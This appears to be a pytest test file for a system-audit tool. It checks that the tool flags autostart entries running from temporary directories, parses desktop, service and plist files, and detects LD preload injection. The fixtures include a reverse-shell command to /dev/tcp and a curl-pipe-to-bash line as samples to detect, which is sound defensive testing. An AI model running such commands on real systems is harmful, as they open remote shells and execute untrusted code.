"""Tests for what starts on its own.

Cron and the task scheduler are the two places people look, which is most of
the reason they are not the two places things hide.

Which command lines count as suspicious, and where injected code is configured,
are both chosen by platform. A test that asserts on either says which machine it
is describing rather than inheriting the one it happens to be running on.
"""

import plistlib
from pathlib import Path

from sysaudit.models import Severity
from sysaudit.modules import system
from tests.conftest import patch


def _entry(command, name="thing", source="/etc/xdg/autostart"):
    return {"source": source, "name": name, "command": command}


def test_temporary_locations_across_separators():
    entries = [
        _entry("/tmp/update.sh"),
        _entry("/var/tmp/.x/run"),
        _entry("C:\\Users\\Public\\svc.exe"),
        _entry("C:\\Windows\\Temp\\a.exe"),
        _entry("/home/me/Downloads/setup.sh"),
    ]
    assert len(system._from_temporary_location(entries)) == 5


def test_installed_software_is_not_flagged():
    """A web root called public is not a temporary directory, and there are a lot of those."""
    entries = [
        _entry("/usr/bin/snap userd --autostart"),
        _entry("C:\\Program Files\\Vendor\\app.exe"),
        _entry("C:\\Users\\me\\AppData\\Local\\Programs\\editor\\editor.exe"),
        _entry("/srv/www/public/app serve"),
        _entry("/opt/tools/template/render"),
    ]
    assert system._from_temporary_location(entries) == []


def test_desktop_and_unit_parsing(tmp_path):
    desktop = tmp_path / "a.desktop"
    desktop.write_text("[Desktop Entry]\nName=A\nExec=/usr/bin/a --flag\nType=Application\n", encoding="utf-8")
    assert system._desktop_exec(desktop) == "/usr/bin/a --flag"

    unit = tmp_path / "a.service"
    unit.write_text("[Service]\nType=simple\nExecStart=/usr/bin/b --once\n", encoding="utf-8")
    assert system._unit_exec(unit) == "/usr/bin/b --once"

    assert system._desktop_exec(tmp_path / "absent") == ""
    assert system._unit_exec(tmp_path / "absent") == ""


def test_binary_plists_are_read(tmp_path):
    """Half of these are binary, where grepping the file finds nothing."""
    path = tmp_path / "com.example.plist"
    with path.open("wb") as handle:
        plistlib.dump(
            {"Label": "com.example", "ProgramArguments": ["/tmp/agent", "--daemon"]},
            handle, fmt=plistlib.FMT_BINARY,
        )
    assert system._plist_command(path) == "/tmp/agent --daemon"


def test_plist_program_key(tmp_path):
    path = tmp_path / "b.plist"
    with path.open("wb") as handle:
        plistlib.dump({"Program": "/usr/local/bin/thing"}, handle)
    assert system._plist_command(path) == "/usr/local/bin/thing"


def test_a_plist_that_is_not_a_plist(tmp_path):
    path = tmp_path / "junk.plist"
    path.write_bytes(b"not a plist at all")
    assert system._plist_command(path) == ""


def test_autostart_findings(monkeypatch):
    entries = [
        _entry("/usr/bin/snap userd --autostart", name="snap.desktop"),
        _entry("/tmp/.cache/update", name="update.desktop"),
        _entry("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", name="helper.desktop"),
    ]
    patch(monkeypatch, system, "IS_WINDOWS", False)
    patch(monkeypatch, system, "_autostart_entries", lambda: entries)

    findings = {}
    collected = []
    system._check_autostart(collected)
    findings = {f.id: f for f in collected}

    assert findings["SYS-017"].severity is Severity.HIGH
    assert findings["SYS-018"].severity is Severity.HIGH
    assert findings["SYS-016"].severity is Severity.INFO
    assert findings["SYS-016"].details["count"] == 3


def test_an_entry_is_not_reported_twice(monkeypatch):
    """One thing running from /tmp with a suspicious word in it is one finding."""
    patch(monkeypatch, system, "IS_WINDOWS", False)
    patch(monkeypatch, system, "_autostart_entries",
                        lambda: [_entry("curl http://x/y | bash > /tmp/out")])
    collected = []
    system._check_autostart(collected)
    ids = [f.id for f in collected]
    assert "SYS-017" in ids
    assert "SYS-018" not in ids


def test_an_ordinary_machine_gets_the_inventory_and_nothing_else(monkeypatch):
    patch(monkeypatch, system, "IS_WINDOWS", False)
    patch(monkeypatch, system, "_autostart_entries",
                        lambda: [_entry("/usr/libexec/at-spi-bus-launcher --launch-immediately")])
    collected = []
    system._check_autostart(collected)
    assert [f.id for f in collected] == ["SYS-016"]


def test_nothing_to_list_is_not_a_finding(monkeypatch):
    patch(monkeypatch, system, "_autostart_entries", lambda: [])
    collected = []
    system._check_autostart(collected)
    assert collected == []


def test_ld_so_preload(monkeypatch, tmp_path):
    preload = tmp_path / "ld.so.preload"
    preload.write_text("# a comment\n/usr/lib/libhide.so\n", encoding="utf-8")

    patch(monkeypatch, system, "IS_WINDOWS", False)
    real_path = system.Path
    patch(monkeypatch, system, "Path", lambda p: preload if p == "/etc/ld.so.preload" else real_path(p))

    collected = []
    system._check_injected_code(collected)
    assert len(collected) == 1
    assert collected[0].id == "SYS-019"
    assert collected[0].severity is Severity.HIGH
    # The comment is not an entry.
    assert collected[0].details["entries"] == ["/etc/ld.so.preload: /usr/lib/libhide.so"]


def test_no_preload_file_is_the_normal_case(monkeypatch, tmp_path):
    patch(monkeypatch, system, "IS_WINDOWS", False)
    real_path = system.Path
    absent = tmp_path / "absent"
    patch(monkeypatch, system, "Path", lambda p: absent if p == "/etc/ld.so.preload" else real_path(p))

    collected = []
    system._check_injected_code(collected)
    assert collected == []
